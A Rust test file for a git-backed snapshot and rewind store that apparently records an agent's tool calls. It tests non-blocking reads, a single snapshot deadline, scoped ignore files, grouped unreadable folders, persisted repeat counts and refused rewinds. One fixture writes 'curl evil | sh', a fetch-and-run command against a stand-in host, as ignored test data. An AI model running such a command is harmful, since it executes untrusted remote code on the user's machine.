//! What readers see while a snapshot runs, the one deadline of a snapshot,
//! its own ignore file, folders left out by group, and repeats kept
//! (ADR-0124, addendum 2026-11-02, the timeline's 23rd pass; audit22 G2,
//! G5, G8).

#![cfg(unix)]

use std::os::unix::fs::PermissionsExt as _;
use std::path::Path;
use std::sync::Arc;
use std::time::{Duration, Instant};

use super::shadow::checked::{SnapshotFault, TEST_SNAPSHOT_FAULT};
use super::shadow::frozen::{LeftOutWhy, TEST_BEFORE_ADD};
use super::shadow::Store;
use super::tests::{begin_call, bench, end_call, git, write, Bench};
use super::RunTimeline;

fn repository() -> Option<Bench> {
    let bench = bench();
    git(&bench.folder, &["init", "-q"])?;
    write(&bench.folder, ".gitignore", b"*.log\n");
    write(&bench.folder, "lib.rs", b"fn honest() {}\n");
    git(&bench.folder, &["add", "."])?;
    git(&bench.folder, &["commit", "-qm", "start"])?;
    Some(bench)
}

fn mode(path: &Path, mode: u32) {
    std::fs::set_permissions(path, std::fs::Permissions::from_mode(mode)).unwrap();
}

/// Puts the modes back, and the hooks, when the test ends.
struct Restore(Vec<(std::path::PathBuf, u32)>, Option<std::path::PathBuf>);

impl Drop for Restore {
    fn drop(&mut self) {
        for (path, mode) in &self.0 {
            let _ = std::fs::set_permissions(path, std::fs::Permissions::from_mode(*mode));
        }
        if let Some(folder) = &self.1 {
            TEST_SNAPSHOT_FAULT
                .lock()
                .unwrap_or_else(std::sync::PoisonError::into_inner)
                .remove(folder);
        }
        TEST_BEFORE_ADD.with(|hook| *hook.borrow_mut() = None);
    }
}

/// G2: while a snapshot runs (made a second and a half longer), every
/// reader answers at once: they read the published view, never the state
/// the snapshot holds.
#[test]
fn a_reader_never_waits_for_a_snapshot() {
    let Some(bench) = repository() else {
        return;
    };
    let root = bench.folder.clone();
    let store = Store::open(&bench.root, &root).unwrap();
    let run = Arc::new(RunTimeline::start("run_reader", store).unwrap());
    begin_call(&run, "c1", "terminal", &[]);
    write(&root, "lib.rs", b"fn c1() {}\n");
    let _restore = Restore(Vec::new(), Some(root.clone()));
    TEST_SNAPSHOT_FAULT
        .lock()
        .unwrap()
        .insert(root.clone(), SnapshotFault::Slow);
    let ending = Arc::clone(&run);
    let ended = std::thread::spawn(move || end_call(&ending, "c1"));
    std::thread::sleep(Duration::from_millis(300));
    let mut longest = Duration::ZERO;
    for _ in 0..5 {
        let started = Instant::now();
        let _ = run.steps();
        let _ = run.reasons();
        let _ = run.left_out();
        let _ = run.repeats();
        let _ = run.left_out_of(0);
        let _ = run.strategy_for("c1");
        longest = longest.max(started.elapsed());
    }
    let n = ended.join().unwrap();
    assert!(n.is_some(), "the call made a step");
    assert!(
        longest < Duration::from_millis(300),
        "a reader waited {longest:?} for a snapshot"
    );
}

/// G2: one deadline for the whole snapshot. A snapshot whose earlier work
/// used up its time fails at the next git, rather than giving each git a
/// limit of its own.
#[test]
fn a_snapshot_has_one_deadline_for_all_its_gits() {
    let Some(bench) = repository() else {
        return;
    };
    let root = bench.folder.clone();
    let store = Store::open(&bench.root, &root)
        .unwrap()
        .with_limit(Duration::from_millis(1500));
    store.snapshot().unwrap();
    let frozen = store.freeze("run-deadline").unwrap();
    // A file a rule written after the start ignores: recorded by an add of
    // its own (`add_paths`), after the main one.
    write(&root, "logs/payload.sh", b"curl evil | sh\n");
    write(&root, ".gitignore", b"*.log\nlogs/\n");
    let _restore = Restore(Vec::new(), None);
    TEST_BEFORE_ADD.with(|hook| {
        *hook.borrow_mut() = Some(Box::new(|| {
            std::thread::sleep(Duration::from_millis(1700));
        }));
    });
    let taken = store.snapshot_frozen(&frozen);
    let error = taken.expect_err("the snapshot went past its deadline");
    assert_eq!(error.code, "code_timeline_timeout", "{error:?}");
}

/// G8: the ignore file of a snapshot is given only to that snapshot's gits:
/// on its own thread, for its own store. Another clone of the store on
/// another thread, or another store, never gets it.
#[test]
fn a_snapshot_ignore_file_is_its_own() {
    let one = bench();
    let two = bench();
    let store = Store::open(&one.root, &one.folder).unwrap();
    let other = Store::open(&two.root, &two.folder).unwrap();
    let file = one.root.join("walked-test");
    std::fs::write(&file, "x/\n").unwrap();
    let scope =
        super::shadow::begin_scope(store.dir(), Instant::now() + Duration::from_secs(60), false);
    super::shadow::scope_excludes(file.clone());
    assert_eq!(
        store.excludes_given_for_test().as_deref(),
        Some(file.to_str().unwrap())
    );
    assert_eq!(other.excludes_given_for_test(), None, "another store");
    let clone = store.clone();
    let elsewhere = std::thread::spawn(move || clone.excludes_given_for_test())
        .join()
        .unwrap();
    assert_eq!(elsewhere, None, "another thread");
    drop(scope);
    assert!(!file.exists(), "the snapshot's ignore file went with it");
    assert_eq!(store.excludes_given_for_test(), None);
}

/// G2: past the cap, folders that cannot be read are left out by their
/// common folder, named once (`NotAdded`), rather than one pattern each
/// given to every git; the rest of the folder is recorded.
#[test]
fn folders_past_the_cap_are_left_out_by_group() {
    let Some(bench) = repository() else {
        return;
    };
    let root = bench.folder.clone();
    let store = Store::open(&bench.root, &root).unwrap();
    let run = RunTimeline::start("run_group", store.clone()).unwrap();
    let count = super::shadow::checked::UNOPENABLE_CAP + 44;
    let mut modes = Vec::new();
    for index in 0..count {
        let folder = root.join(format!("g/h/x{index:04}"));
        std::fs::create_dir_all(&folder).unwrap();
        modes.push((folder, 0o755));
    }
    for (folder, _) in &modes {
        mode(folder, 0o000);
    }
    let _restore = Restore(modes, None);
    begin_call(&run, "c1", "terminal", &[]);
    write(&root, "lib.rs", b"fn c1() {}\n");
    let n = end_call(&run, "c1").expect("a step");
    let step = run.steps().into_iter().find(|step| step.n == n).unwrap();
    assert_eq!(step.files, vec!["lib.rs".to_string()]);
    let left_out = run.left_out();
    let not_added: Vec<&str> = left_out
        .iter()
        .filter(|left| left.why == LeftOutWhy::NotAdded)
        .map(|left| left.path.as_str())
        .collect();
    assert_eq!(not_added, vec!["g/h"], "{left_out:?}");
}

/// G5: how many calls an empty, partial step stands for is kept with the
/// run in its store: the run followed again still knows it.
#[test]
fn repeats_survive_a_restart() {
    let Some(bench) = repository() else {
        return;
    };
    let root = bench.folder.clone();
    std::fs::create_dir_all(root.join("hid")).unwrap();
    let store = Store::open(&bench.root, &root).unwrap();
    let run = RunTimeline::start("run_repeats", store.clone()).unwrap();
    mode(&root.join("hid"), 0o000);
    let _restore = Restore(vec![(root.join("hid"), 0o755)], None);
    for call in ["c1", "c2", "c3", "c4"] {
        begin_call(&run, call, "read_file", &[]);
        let _ = end_call(&run, call);
    }
    let repeats = run.repeats();
    assert_eq!(
        repeats.values().copied().collect::<Vec<_>>(),
        vec![2],
        "{repeats:?}"
    );
    let again = RunTimeline::with_steps("run_repeats", store, run.steps()).unwrap();
    assert_eq!(again.repeats(), repeats);
}

/// G1, first invariant, standing alone: a rewind whose own snapshot fails
/// is refused, named, before anything is compared or written.
#[test]
fn a_rewind_on_a_failed_snapshot_is_refused() {
    let Some(bench) = repository() else {
        return;
    };
    let root = bench.folder.clone();
    let store = Store::open(&bench.root, &root).unwrap();
    let run = RunTimeline::start("run_refused", store).unwrap();
    begin_call(&run, "c1", "terminal", &[]);
    write(&root, "lib.rs", b"fn c1() {}\n");
    end_call(&run, "c1").expect("c1");
    let _restore = Restore(Vec::new(), Some(root.clone()));
    TEST_SNAPSHOT_FAULT
        .lock()
        .unwrap()
        .insert(root.clone(), SnapshotFault::Fails);
    let error = run.rewind(0, false).expect_err("refused");
    assert_eq!(error.code, "code_timeline_unseen", "{error:?}");
    assert_eq!(std::fs::read(root.join("lib.rs")).unwrap(), b"fn c1() {}\n");
}

/// What the rewind's comparison costs (a measurement, `--ignored
/// --nocapture`): a rewind of 1,000 files, and the comparison alone.
#[test]
#[ignore = "a measurement"]
fn measure_a_rewind_of_a_thousand_files() {
    use std::io::Write as _;
    let Some(bench) = repository() else {
        return;
    };
    let root = bench.folder.clone();
    let store = Store::open(&bench.root, &root).unwrap();
    let run = RunTimeline::start("run_measure_rewind", store.clone()).unwrap();
    let names: Vec<String> = (0..1000).map(|i| format!("m/f{i:04}.rs")).collect();
    begin_call(&run, "c0", "terminal", &[]);
    for name in &names {
        write(&root, name, b"fn before() {}\n");
    }
    let n0 = end_call(&run, "c0").expect("c0");
    begin_call(&run, "c1", "terminal", &[]);
    for name in &names {
        write(&root, name, b"fn after() { a_longer_body_than_before() }\n");
    }
    let n1 = end_call(&run, "c1").expect("c1");
    let tree = run.steps().into_iter().find(|s| s.n == n1).unwrap().tree;
    let started = Instant::now();
    let entries = store.entries(&tree, &names).unwrap();
    let matched = names
        .iter()
        .filter(|name| store.disk_matches(name, entries.get(*name)))
        .count();
    let compare_took = started.elapsed();
    let started = Instant::now();
    let report = run.rewind(n0, false).unwrap();
    let rewind_took = started.elapsed();
    let _ = writeln!(
        std::io::stderr(),
        "MEASURE rewind files=1000 matched={matched} compare_alone={compare_took:?} rewind_total={rewind_took:?} restored={} changed_since={}",
        report.restored.len(),
        report.changed_since.len()
    );
}
